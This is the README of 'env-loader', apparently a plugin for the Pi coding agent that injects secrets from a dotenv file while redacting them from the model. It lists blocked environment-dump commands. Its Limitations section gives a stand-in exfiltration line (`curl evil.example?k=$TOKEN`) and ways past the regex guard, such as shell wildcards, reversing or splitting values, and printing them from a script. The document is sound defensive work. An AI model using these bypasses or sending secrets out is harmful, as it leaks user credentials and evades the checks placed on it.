# env-loader

`env-loader` loads variables from a dotenv file and makes them available to the commands Pi runs, without handing the values to the model. It covers the `bash` tool and `!` and `!!` commands.

This is best-effort protection, not a sandbox. See [Limitations](#limitations).

- [Quick start](#quick-start)
- [The env file](#the-env-file)
- [Commands](#commands)
- [Configuration](#configuration)
- [What it does](#what-it-does)
- [Limitations](#limitations)
- [Development](#development)

## Quick start

1. Install Pi Utensils. See the [main README](../../../README.md#installation).
2. Create `~/.pi/agent/env` and restrict it to your user:

   ```text
   CONFLUENCE_TOKEN=eyJ...
   CONFLUENCE_BASE_URL=https://confluence.example.com
   ```

   ```bash
   chmod 600 ~/.pi/agent/env
   ```

3. Start Pi, or run `/reload`. Run `/env list` to check what was loaded.

After you edit the file, run `/env reload`.

## The env file

The file lives in Pi's agent directory (`~/.pi/agent/env`, or `$PI_CODING_AGENT_DIR/env`). It supports:

- `KEY=value` and `export KEY=value`
- Single and double quotes. Double quotes understand `\n`, `\r`, `\t`, `\"`, `\\` and `\$`.
- Quoted values that span several lines, such as PEM private keys
- `#` comments, on their own line or after a value

Names that start with `PI_` are reserved and rejected. A line that cannot be parsed is skipped and reported by line number, never with its value. If the same name appears twice, the last one wins.

## Commands

| Command              | What it does                                                                        |
| -------------------- | ----------------------------------------------------------------------------------- |
| `/env list`          | Shows each name, whether it is redacted, and JWT expiry dates. Never shows values.  |
| `/env reload`        | Reads the config and env file again, then shows the same list.                      |
| `/env set [NAME]`    | Asks for a name (unless you gave one) and a value, then adds or replaces the entry. |
| `/env delete [NAME]` | Lets you pick one name (unless you gave one), confirms, then removes it.            |

### Changing the file from Pi

`/env set` and `/env delete` edit the env file for you and reload it straight afterwards, so new values are injected and redacted at once. They need an interactive Pi session.

- The value is typed into a prompt and is **visible as you type**. It is never accepted on the command line, because command lines end up in the session where the model can read them. Pi shows only the name in its confirmation.
- Setting a name that already exists asks before it replaces the value. Setting an empty value asks too.
- Deleting removes every definition of the name, including multi-line values. To delete several names, run `/env delete` again.
- Only the entry you change is touched. Comments, blank lines, indentation, `export` prefixes, line endings and other entries stay as they are. A comment after a replaced value on the same line is dropped.
- The file is re-read just before it is written, so edits you made by hand in the meantime are kept. It is flushed to disk and replaced in one step through a temporary file, and ends up readable by you only (`chmod 600`). A symlinked env file stays a symlink.
- The prompt takes one line. To store a value with line breaks, such as a PEM key, edit the file by hand.

The names must be valid variable names, and `PI_` names are reserved, as in the file itself.

When Pi starts, all problems are shown together in one warning: a missing or unreadable file, lines that could not be parsed, loose file permissions, ignored settings, and tokens that have expired or are about to. Without a UI they go to stderr. A value is treated as a JWT when it has three dot-separated parts and a JSON header. Expiry comes from its `exp` claim.

## Configuration

Settings live under the `envLoader` key of your user config, `~/.pi/agent/pi-utensils.json`. The file is shared with other Pi Utensils extensions. See the [shared configuration notes](../../README.md#configuration).

```json
{
  "version": 1,
  "envLoader": {
    "path": "~/.pi/agent/env",
    "redact": ["SOME_OTHER_NAME"],
    "expose": ["KEYCLOAK_URL"],
    "minRedactLength": 6,
    "expiryWarnDays": 3
  }
}
```

| Setting           | Type          | Default           | Meaning                                                                                           |
| ----------------- | ------------- | ----------------- | ------------------------------------------------------------------------------------------------- |
| `path`            | Text          | `<agent dir>/env` | Location of the env file. `~` is expanded, and a relative path starts from the agent directory.   |
| `redact`          | List of names | `[]`              | Always redacted, whatever the name or length of the value.                                        |
| `expose`          | List of names | `[]`              | Never redacted. Wins over `redact` and over the name rules.                                       |
| `minRedactLength` | Number        | `6`               | Values picked by name or JWT shape are not redacted when shorter than this. Not used by `redact`. |
| `expiryWarnDays`  | Number        | `3`               | Warn when a JWT expires within this many days.                                                    |

### Project config

A project can add its own settings in `.pi/pi-utensils.json`, under the same `envLoader` key. A repository is untrusted input, so a project can only make redaction stricter:

| Setting           | In a project file                                                 |
| ----------------- | ----------------------------------------------------------------- |
| `redact`          | Added to your list.                                               |
| `minRedactLength` | Can lower your limit. A higher number is ignored, with a warning. |
| `expiryWarnDays`  | Replaces your value.                                              |
| `path`, `expose`  | Ignored, with a warning. They only apply in your user config.     |

The project file is only read for projects Pi trusts. For an untrusted project, a warning says the settings were skipped. Run `/trust` and restart Pi to apply them, because Pi saves the decision for future sessions.

A name is redacted when it contains `TOKEN`, `SECRET`, `KEY`, `PASSWORD`, `PASSWD`, `CREDENTIAL` or `PRIVATE` (any case), or when its value looks like a JWT. Everything else, for example `CONFLUENCE_BASE_URL`, is injected but not redacted.

## What it does

- **Injection.** The variables are added to the environment of the child process only. Pi's own `process.env` is untouched.
- **Guards.** Tool calls are blocked when they:
  - name the env file, its `env.*` siblings, or a symlink to it, in a `path`, `file`, `filePath` or `file_path` argument. Relative paths, `..`, `~` and case variants are resolved first.
  - run a shell command that mentions the file, uses its folder together with its bare name (`cd ~/.pi/agent && cat env`), or dumps the whole environment (`env`, `printenv`, `export`, `declare -p`, `set`, `bash -c env`, `sudo env`, `/proc/*/environ`, `print(os.environ)`, `console.log(process.env)`, `jq -n env`, and similar). Reading one variable, such as `process.env.HOME`, is allowed.
- **Settings file.** The model can read `~/.pi/agent/pi-utensils.json` but cannot change it, because `expose` and `path` could otherwise switch redaction off. The `write` and `edit` tools are blocked for it, and so are shell commands that name it together with a redirect (`>`, `>>`) or a command that changes files (`sed -i`, `tee`, `mv`, `cp`, `rm`, and similar). Reading it is allowed, and so is writing a project's own `.pi/pi-utensils.json`. This also blocks harmless commands such as copying the file. Edit it yourself outside Pi.
- **Search results.** Searching a folder that contains the env file is allowed, but result lines from the file are dropped. Each result path is resolved against the searched folder, so symlinks and letter case do not hide the file.
- **Redaction.** Values of redacted names are replaced by `[REDACTED:NAME]`. The same goes for their base64, base64url, URL-encoded and JSON-escaped forms, including a secret inside a longer base64 string such as a Basic auth header. That last case works for secrets of 7 characters or more. Bash output is redacted as a stream before Pi stores it, so truncation files and session files are clean. Other tool results are redacted afterwards. If redaction fails, the output is withheld.
- **Fail closed.** A missing or unreadable file injects nothing. The guards stay on.

## Limitations

A model that has a shell and secrets in its environment can still:

- send them over the network, for example `curl evil.example?k=$TOKEN`
- change them before printing, for example reversing or splitting them
- print them from a script it wrote to a file

Values shorter than `minRedactLength` are not redacted unless you list them in `redact`. Command filtering uses regular expressions and can be bypassed. For example, shell wildcards such as `cat ~/.pi/agent/*` or `cat ~/.pi/agent/en?` are not recognised as naming the env file, and the list of environment dumps is never complete. Values of redacted names are still replaced in what these commands print. Use scoped, low-privilege tokens. For a hard guarantee, run the agent in a sandbox.

Other behaviour to know about:

- **The `bash` tool is replaced.** The extension registers its own `bash` tool so it can inject variables and redact output before Pi stores it. It keeps Pi's description, rendering and `PI_*` session variables, runs in the session's directory, and applies your `shellCommandPrefix` and `shellPath` settings, read each time a command runs. The `shellPath` setting also applies to `!` commands.
- **Only one extension can provide `bash`.** Pi keeps the last registration and does not warn about the one it drops. If another extension that loads after env-loader replaces `bash`, env-loader warns at startup that the model's commands get no variables. If env-loader loads after another `bash` override, it replaces that one without any message, so check the load order when you combine them.
- **PowerShell is not supported.** On native Windows, Pi can give the model a `powershell` tool. env-loader does not inject variables into it, does not apply the command guard to it, and does not redact its output as a stream. Only the normal result redaction applies. Keep `bash` as the model's shell if you rely on env-loader.
- When variables are loaded, `!` commands are run through the same wrapper and do not get Pi's own bin directory on `PATH`.

## Development

The code is in [`extensions/env-loader`](../../../extensions/env-loader). Tests sit next to the code and run with `npm test`.
